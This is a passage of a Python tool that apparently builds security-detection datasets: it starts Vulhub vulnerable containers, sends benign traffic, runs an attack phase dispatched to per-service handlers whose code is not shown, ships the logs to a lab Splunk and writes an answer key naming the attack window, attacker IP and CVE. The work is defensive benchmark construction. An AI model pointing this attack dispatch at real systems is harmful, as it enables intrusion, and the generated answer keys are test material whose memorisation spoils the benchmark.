    match = re.match(stream.time_regex, line) if stream.time_regex else None
    if not match:
        return _safe_timestamp(line, year)
    try:
        parsed = datetime.strptime(match.group(1), stream.time_format)
    except ValueError:
        return None
    return parsed.replace(tzinfo=UTC).timestamp()


def _read_container_stream(container: str, path: str, stream: Stream, since: float) -> str:
    """Whole window file, minus lines timestamped before the capture started."""
    result = lab_host._host_exec(
        f"docker exec {shlex.quote(container)} cat {shlex.quote(path)}", timeout=30
    )
    if not result.get("ok"):
        raise RuntimeError(
            f"could not read {path} from {container}: {result.get('output', '')[:200]}"
        )
    year = datetime.now(UTC).year
    kept = []
    for line in str(result.get("output", "")).splitlines():
        timestamp = _stream_time(line, stream, year)
        if timestamp is None or timestamp >= since:
            kept.append(line)
    return "\n".join(kept)


def _compose_service_env(compose_path: str, images: tuple[str, ...]) -> dict[str, str]:
    """Environment of the compose service matching one of `images` (docker compose config)."""
    result = lab_host._host_exec(
        f"docker compose -f {shlex.quote(compose_path)} config", timeout=30
    )
    if not result.get("ok"):
        return {}
    text = str(result.get("output", ""))
    marker = text.find("name:")
    if marker != -1:
        text = text[marker:]
    try:
        config = yaml.safe_load(text)
    except yaml.YAMLError:
        return {}
    for service in (config or {}).get("services", {}).values():
        image = str(service.get("image") or "")
        repository = image.split("@", 1)[0].rsplit(":", 1)[0].rsplit("/", 1)[-1]
        if repository not in images:
            continue
        env = service.get("environment") or {}
        if isinstance(env, dict):
            return {str(key): str(value) for key, value in env.items()}
        return dict(part.split("=", 1) for part in env if "=" in part)
    return {}


def _resolve_profile_env(profile: ServiceLogProfile, compose_env: dict[str, str]) -> dict[str, str]:
    """Credentials for {KEY} argv placeholders: compose environment first, profile defaults second."""
    env = dict(profile.env_defaults)
    for key in profile.env_keys:
        if key in compose_env:
            env[key] = compose_env[key]
    return env


def _substitute_env(argv: tuple[str, ...], env: dict[str, str]) -> tuple[str, ...]:
    """Fill {KEY} argv placeholders; drop an empty -p and any unresolved placeholder."""
    unresolved = re.compile(r"\{[A-Z][A-Z0-9_]*\}")
    parts = []
    for element in argv:
        replaced = element
        for key, value in env.items():
            replaced = replaced.replace("{" + key + "}", value)
        if replaced == "-p" or unresolved.search(replaced):
            continue
        parts.append(replaced)
    return tuple(parts)


class _TelemetrySession:
    """One target's service-log profile across its capture window."""

    def __init__(self) -> None:
        self.profile: ServiceLogProfile | None = None
        self.containers: list[str] = []
        self._address = ("", 0)
        self._enable: tuple[Exec | Http, ...] = ()
        self._reset: tuple[Exec | Http, ...] = ()

    def begin(
        self,
        kind: str,
        containers: list[str],
        host: str,
        port: int,
        compose_path: str | None = None,
    ) -> None:
        profile = service_log_profiles.PROFILES.get(kind)
        if profile is None:
            return
        self.profile = profile
        self._address = (host, port)
        images = _container_images(containers)
        self.containers = [c for c in containers if images[c] in profile.images]
        env = _resolve_profile_env(
            profile,
            _compose_service_env(compose_path, profile.images)
            if compose_path and profile.env_keys
            else {},
        )
        self._enable = tuple(
            Exec(_substitute_env(step.argv, env), step.detach) if isinstance(step, Exec) else step
            for step in profile.enable
        )
        self._reset = tuple(
            Exec(_substitute_env(step.argv, env), step.detach) if isinstance(step, Exec) else step
            for step in profile.reset
        )
        self._run(self._enable)

    def stdout_sourcetype(self, container: str) -> str | None:
        if self.profile and self.profile.log_sourcetype and container in self.containers:
            return self.profile.log_sourcetype
        return None

    def collect(self, since: float) -> list[tuple[str, Stream, str]]:
        if self.profile is None:
            return []
        collected = []
        for container in self.containers:
            for stream in self.profile.streams:
                for path in _list_container_files(container, stream.glob):
                    collected.append(
                        (path, stream, _read_container_stream(container, path, stream, since))
                    )
        return collected

    def end(self) -> None:
        """Best effort: the container is disposable, and a failed reset must not fail a capture."""
        if self.profile is None:
            return
        try:
            self._run(self._reset)
        except Exception:
            pass

    def _run(self, steps: tuple[Exec | Http, ...]) -> None:
        host, port = self._address
        for step in steps:
            if isinstance(step, Http):
                _run_profile_http(step, host, port)
            else:
                for container in self.containers:
                    _run_profile_exec(container, step)


def _stream_events(
    target_host: str, index: str, streams: list[tuple[str, Stream, str]]
) -> list[dict[str, Any]]:
    year = datetime.now(UTC).year
    events: list[dict[str, Any]] = []
    for path, stream, output in streams:
        for line in output.splitlines():
            line = line.replace("\x00", "")
            if not line.strip():
                continue
            event: dict[str, Any] = {
                "host": target_host,
                "index": index,
                "source": path,
                "sourcetype": stream.sourcetype,
                "event": line,
            }
            timestamp = _stream_time(line, stream, year)
            if timestamp is not None:
                event["time"] = timestamp
            events.append(event)
    return events


def _log_events(
    target_id: str,
    target_host: str,
    index: str,
    logs: list[tuple[str, str]],
    *,
    container_file_logs: list[tuple[str, str]] | None = None,
    telemetry: _TelemetrySession,
) -> list[dict[str, Any]]:
    _target, _path, kind = _target_details(target_id)
    events: list[dict[str, Any]] = []
    year = datetime.now(UTC).year
    for container, output in logs:
        for line in output.splitlines():
            line = line.replace("\x00", "")
            if not line.strip():
                continue
            match = _DOCKER_TS_RE.match(line)
            timestamp = _safe_timestamp(match.group(1), year) if match else None
            raw = match.group(2) if match else line
            if not raw.strip():
                continue
            event: dict[str, Any] = {
                "host": target_host,
                "index": index,
                "source": f"/var/log/{kind}/stdout.log",
                "sourcetype": telemetry.stdout_sourcetype(container)
                or canonical_sourcetype(target_id, raw),
                "event": raw,
            }
            if timestamp is not None:
                event["time"] = timestamp
            events.append(event)
    for container_path, output in container_file_logs or ():
        for line in output.splitlines():
            line = line.replace("\x00", "")
            if not line.strip():
                continue
            timestamp = _safe_timestamp(line, year)
            event = {
                "host": target_host,
                "index": index,
                "source": container_path,
                "sourcetype": canonical_sourcetype(target_id, line),
                "event": line,
            }
            if timestamp is not None:
                event["time"] = timestamp
            events.append(event)
    return events


def _ensure_splunk_index(index: str) -> None:
    base_url = os.environ.get("LAB_SPLUNK_URL", "https://10.0.1.30:8089").rstrip("/")
    auth = (
        os.environ.get("LAB_SPLUNK_USER", "admin"),
        os.environ.get("LAB_SPLUNK_PASSWORD", ""),
    )
    response = httpx.request(
        "POST",
        f"{base_url}/services/data/indexes",
        data={"name": index, "frozenTimePeriodInSecs": "946080000"},
        auth=auth,
        timeout=30.0,
        verify=False,
    )
    if response.status_code not in {201, 409}:
        raise RuntimeError(f"Splunk index creation failed with HTTP {response.status_code}")


_CORRUPT_HOSTS = frozenset(
    {
        "2026",
        "INFO",
        "error",
        "UTC",
        "notice",
        "warn",
        "Warning",
        "WARN",
        "GMT",
        "ERROR",
        "unknown",
        "CST",
        "EST",
        "PST",
        "PDT",
        "EDT",
        "CDT",
    }
)


def _as_list(value: Any) -> list[str]:
    if value is None:
        return []
    if isinstance(value, list):
        return [str(item) for item in value]
    return [str(value)]


def _as_float(value: Any) -> float | None:
    try:
        return float(value)
    except (TypeError, ValueError):
        return None


def _find_unexpected_hosts(
    observed: list[str],
    expected: Iterable[str],
) -> list[str]:
    """Return observed hosts that do not match any expected host (exact or short-name)."""
    expected_set: set[str] = set()
    for h in expected:
        expected_set.add(h.casefold())
        expected_set.add(h.split(".")[0].casefold())
    return [
        obs
        for obs in observed
        if obs.casefold() not in expected_set and obs.split(".")[0].casefold() not in expected_set
    ]


def _verify_index_accuracy(
    index: str,
    expected_min_events: int = 1,
    expected_hosts: Iterable[str] | None = None,
) -> dict[str, Any]:
    """Read-only post-ingest gate: count, time range and host sanity for one index."""
    base_url = os.environ.get("LAB_SPLUNK_URL", "https://10.0.1.30:8089").rstrip("/")
    auth = (
        os.environ.get("LAB_SPLUNK_USER", "admin"),
        os.environ.get("LAB_SPLUNK_PASSWORD", ""),
    )
    search = (
        f"search index={index} | stats count min(_time) as tmin max(_time) as tmax "
        "values(host) as hosts values(sourcetype) as sourcetypes"
    )
    issues: list[str] = []
    row: dict[str, Any] = {}
    try:
        response = httpx.request(
            "POST",
            f"{base_url}/services/search/jobs/export",
            data={
                "search": search,
                "earliest_time": "0",
                "latest_time": "now",
                "output_mode": "json",
            },
            auth=auth,
            timeout=60.0,
            verify=False,
        )
        if response.status_code != 200:
            issues.append(f"accuracy search failed with HTTP {response.status_code}")
        else:
            for line in response.text.splitlines():
                line = line.strip()
                if not line:
                    continue
                try:
                    payload = json.loads(line)
                except ValueError:
                    continue
                if isinstance(payload, dict) and isinstance(payload.get("result"), dict):
                    row = payload["result"]
    except httpx.HTTPError as exc:
        issues.append(f"accuracy search error: {type(exc).__name__}")
    try:
        event_count = int(row.get("count", 0))
    except (TypeError, ValueError):
        event_count = 0
    tmin = _as_float(row.get("tmin"))
    tmax = _as_float(row.get("tmax"))
    hosts = sorted(_as_list(row.get("hosts")))
    sourcetypes = sorted(_as_list(row.get("sourcetypes")))
    corrupt_hosts = [host for host in hosts if host in _CORRUPT_HOSTS]
    if event_count < expected_min_events:
        issues.append(f"event_count {event_count} < expected_min_events {expected_min_events}")
    if corrupt_hosts:
        issues.append(f"corrupt host values: {corrupt_hosts}")
    if tmin is None or tmax is None:
        issues.append("missing _time range")
    unexpected_hosts = _find_unexpected_hosts(hosts, expected_hosts) if expected_hosts else []
    if unexpected_hosts:
        issues.append(f"unexpected host values: {unexpected_hosts}")
    return {
        "passed": event_count >= expected_min_events
        and not corrupt_hosts
        and tmin is not None
        and tmax is not None
        and not unexpected_hosts,
        "event_count": event_count,
        "tmin": tmin,
        "tmax": tmax,
        "hosts": hosts,
        "sourcetypes": sourcetypes,
        "corrupt_hosts": corrupt_hosts,
        "unexpected_hosts": unexpected_hosts,
        "issues": issues,
    }


def _accuracy_gate_with_flush_poll(
    index: str,
    expected_hosts: Iterable[str] | None = None,
) -> dict[str, Any]:
    receipt = _verify_index_accuracy(index, expected_min_events=1, expected_hosts=expected_hosts)
    for _ in range(7):  # bounded ~15s wait for Splunk to flush
        if receipt["event_count"] > 0:
            break
        time.sleep(2)
        receipt = _verify_index_accuracy(
            index, expected_min_events=1, expected_hosts=expected_hosts
        )
    return receipt


def _ship_events(index: str, events: list[dict[str, Any]]) -> None:
    hec_base = os.environ.get("LAB_SPLUNK_HEC_URL", "").rstrip("/")
    token = os.environ.get("LAB_SPLUNK_HEC_TOKEN", "")
    if not hec_base or not token:
        raise RuntimeError("LAB_SPLUNK_HEC_URL and LAB_SPLUNK_HEC_TOKEN are required")
    for event in events:
        if event.get("index") != index or event.get("sourcetype") not in CANONICAL_SOURCETYPES:
            raise ValueError("refusing to ship an event outside the canonical capture envelope")
        if set(event) - {"host", "index", "source", "sourcetype", "event", "time"}:
            raise ValueError("refusing to ship event metadata beyond the zero-label envelope")
        response = httpx.request(
            "POST",
            f"{hec_base}/services/collector/event",
            json=event,
            headers={"Authorization": f"Splunk {token}"},
            timeout=30.0,
            verify=False,
        )
        if response.status_code != 200:
            raise RuntimeError(
                f"Splunk HEC rejected an event with HTTP {response.status_code}: "
                f"{response.text[:500]}"
            )
        payload = response.json()
        if payload.get("code", 0) != 0:
            raise RuntimeError(f"Splunk HEC rejected an event with code {payload.get('code')}")


def _write_answer_key(keys_dir: Path, index: str, answer: dict[str, Any]) -> Path:
    keys_dir.mkdir(parents=True, exist_ok=True)
    destination = keys_dir / f"{index}_key.json"
    temporary = destination.with_suffix(".json.tmp")
    temporary.write_text(json.dumps(answer, indent=2) + "\n")
    temporary.replace(destination)
    return destination


def _utc_timestamp() -> str:
    return datetime.now(UTC).isoformat()


def _remote_lxc_epoch() -> float:
    result = lab_host._host_exec_lxc("date -u +%s")
    output = str(result.get("output", "")).strip()
    if not result.get("ok"):
        raise RuntimeError(f"clock preflight failed on LXC 112: {output}")
    try:
        remote_now = float(output)
    except ValueError as exc:
        raise RuntimeError(f"clock preflight returned an invalid UTC epoch: {output}") from exc
    if not math.isfinite(remote_now) or remote_now < 0:
        raise RuntimeError(f"clock preflight returned an invalid UTC epoch: {output}")
    return remote_now


def _clock_sync_preflight(sync_clock: bool) -> float:
    drift = abs(time.time() - _remote_lxc_epoch())
    if drift < 10.0:
        return drift
    if not sync_clock:
        raise RuntimeError(f"clock drift is {drift:.3f}s; expected less than 10.0s")
    sync_result = lab_host._proxmox_exec("chronyc -a makestep", timeout=30)
    if not sync_result.get("ok"):
        raise RuntimeError(
            f"clock drift is {drift:.3f}s and NTP sync failed: {sync_result.get('output', '')}"
        )
    drift = abs(time.time() - _remote_lxc_epoch())
    if drift >= 10.0:
        raise RuntimeError(
            f"clock drift remains {drift:.3f}s after NTP sync; expected less than 10.0s"
        )
    return drift


def run_capture(
    target_id: str,
    index: str,
    benign_requests: int = 200,
    *,
    keep_up: bool = False,
    dry_run: bool = False,
    sync_clock: bool = False,
    no_attack: bool = False,
    host_name: str | None = None,
    keys_dir: Path = KEYS_DIR,
) -> dict[str, Any]:
    _validate_request(index, benign_requests)
    target, path, kind = _target_details(target_id)
    if dry_run:
        return _dry_run_plan(target_id, index, benign_requests)
    clock_drift_s = _clock_sync_preflight(sync_clock)
    target_ref = target_id if target else path
    up_attempted = False
    primary_error = False
    capture_start = _utc_timestamp()
    telemetry = _TelemetrySession()
    try:
        up_attempted = True
        up_result = lab_targets.cmd_up(
            target_ref,
            preferred_container_port=_PREFERRED_CONTAINER_PORTS.get(kind),
            preferred_http=False,
        )
        if up_result.get("status") != "running":
            raise RuntimeError(f"target did not start: {up_result}")
        connect_host = str(
            up_result.get("host") or (target or {}).get("host") or lab_targets.LAB_VULHUB_HOST
        )
        event_host = host_name or connect_host
        port = int(up_result.get("port") or (target or {}).get("port") or 8080)
        containers = _container_names(target_id, path)
        telemetry.begin(kind, containers, connect_host, port, lab_targets._host_compose_path(path))
        benign_count = _send_benign_traffic(
            kind, connect_host, port, target_id, index, benign_requests
        )
        attack_start, attack_end, attack_count, attacker_indicators = _attack_phase(
            kind, connect_host, port, no_attack
        )
        logs = _capture_container_logs(containers, capture_start)
        container_file_logs = _capture_container_files(containers, target_id, keep_up=keep_up)
        events = _log_events(
            target_id,
            event_host,
            index,
            logs,
            container_file_logs=container_file_logs,
            telemetry=telemetry,
        )
        events.extend(
            _stream_events(
                event_host,
                index,
                telemetry.collect(datetime.fromisoformat(capture_start).timestamp()),
            )
        )
        _ensure_splunk_index(index)
        _ship_events(index, events)
        expected_hosts = sorted({e["host"] for e in events}) if events else None
        accuracy_gate = _accuracy_gate_with_flush_poll(index, expected_hosts=expected_hosts)
        cve = (target or {}).get("cve") or _RAW_CVES.get(path.lower())
        answer = {
            "target_id": target_id,
            "attack_window": {"start": attack_start, "end": attack_end} if attack_start else None,
            "attack_start_ts": attack_start,
            "attack_end_ts": attack_end,
            "attacker_ips": [ATTACKER_IP] if not no_attack else [],
            "attacker_indicators": attacker_indicators,
            "target_host": event_host,
            "cve": cve if not no_attack else None,
            "mitre_techniques": ["T1190"] if (cve and not no_attack) else [],
            "clock_drift_s": clock_drift_s,
            "benign_count": benign_count,
            "attack_count": attack_count,
        }
        key_path = _write_answer_key(keys_dir, index, answer)
        return {
            "status": "complete",
            "container_names": containers,
            "target_host": event_host,
            "port": port,
            "clock_drift_s": clock_drift_s,
            "events_captured": len(events),
            "hec_events_accepted": len(events),
            "service_log_profile": telemetry.profile.kind if telemetry.profile else None,
            "answer_key_path": str(key_path),
            "answer_key": answer,
            "accuracy_gate": accuracy_gate,
        }
    except BaseException:
        primary_error = True
        raise
    finally:
        telemetry.end()
        if up_attempted and not keep_up:
            try:
                result = lab_targets.cmd_down(target_ref)
                if result.get("status") != "stopped":
                    raise RuntimeError(f"target teardown failed: {result}")
            except Exception:
                if not primary_error:
                    raise


def _parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(description="Capture bounded Vulhub lab traffic into Splunk")
    parser.add_argument("--target", required=True, help="catalog target ID or raw Vulhub path")
    parser.add_argument("--index", required=True, help="zero-label Splunk index (hb_lab_*)")
    parser.add_argument("--benign-requests", type=int, default=200)
    parser.add_argument("--keep-up", action="store_true", help="leave the Vulhub target running")
    parser.add_argument(
        "--sync-clock",
        action="store_true",
        help="attempt NTP sync if LXC clock drift is at least 10s",
    )
    parser.add_argument(
        "--dry-run", action="store_true", help="print the plan without external actions"
    )
    parser.add_argument(
        "--no-attack",
        action="store_true",
        help="skip the attack phase; capture benign traffic only",
    )
    parser.add_argument(
        "--host-name",
        default=None,
        help="override the event host name (defaults to target IP)",
    )
    return parser


def main() -> None:
    args = _parser().parse_args()
    try:
        result = run_capture(
            args.target,
            args.index,
            args.benign_requests,
            keep_up=args.keep_up,
            dry_run=args.dry_run,
            sync_clock=args.sync_clock,
            no_attack=args.no_attack,
            host_name=args.host_name,
        )
    except Exception as exc:
        print(f"capture failed: {exc}", file=sys.stderr)
        raise SystemExit(1) from exc
    print(json.dumps(result, indent=2))


# Populate dispatch tables after all handler functions are defined.
_BENIGN_DISPATCH["redis"] = ("PING", "TIME", "DBSIZE", "INFO server")
_BENIGN_HANDLERS.update(
    {
        "redis": _redis_command,
        "postgres": _postgres_startup,
        "dns": _dns_query,
        "java_rmi": _rmi_lookup,
        "mysql": _mysql_handshake,
        "opensmtpd": _smtp_ehlo,
        "rsync": _rsync_module_list,
        "samba": _smb_negotiate,
        "rocketmq": _rocketmq_heartbeat,
        "erlang": _erlang_greeting,
        "saltstack": _salt_master_greeting,
    }
)
_ATTACK_HANDLERS.update(
    {
        "redis": _attack_redis,
        "httpd": lambda h, p: _send_web_attack_probe("httpd", h, p),
        "struts2": lambda h, p: _send_web_attack_probe("struts2", h, p),
        "spring": lambda h, p: _send_web_attack_probe("spring", h, p),
        "elasticsearch": lambda h, p: _send_web_attack_probe("elasticsearch", h, p),
        "nginx": _attack_nginx,
        "solr": _attack_solr,
        "postgres": _attack_postgres,
        "tomcat": _attack_tomcat,
        "dns": _attack_dns,
        "java_rmi": _attack_java_rmi,
        "mysql": _attack_mysql,
        "opensmtpd": _attack_smtp,
        "rsync": _attack_rsync,
        "samba": _attack_samba,
        "rocketmq": _attack_rocketmq,
        "erlang": _attack_erlang,
        "saltstack": _attack_saltstack,
    }
)
_BENIGN_FALLBACKS.update(
    {"libssh": _ssh_handshake, "openssh": _ssh_handshake, "inetutils": _telnet_connect}
)
_ATTACK_FALLBACKS.update(
    {"libssh": _attack_ssh, "openssh": _attack_ssh, "inetutils": _attack_telnet}
)


if __name__ == "__main__":
    main()
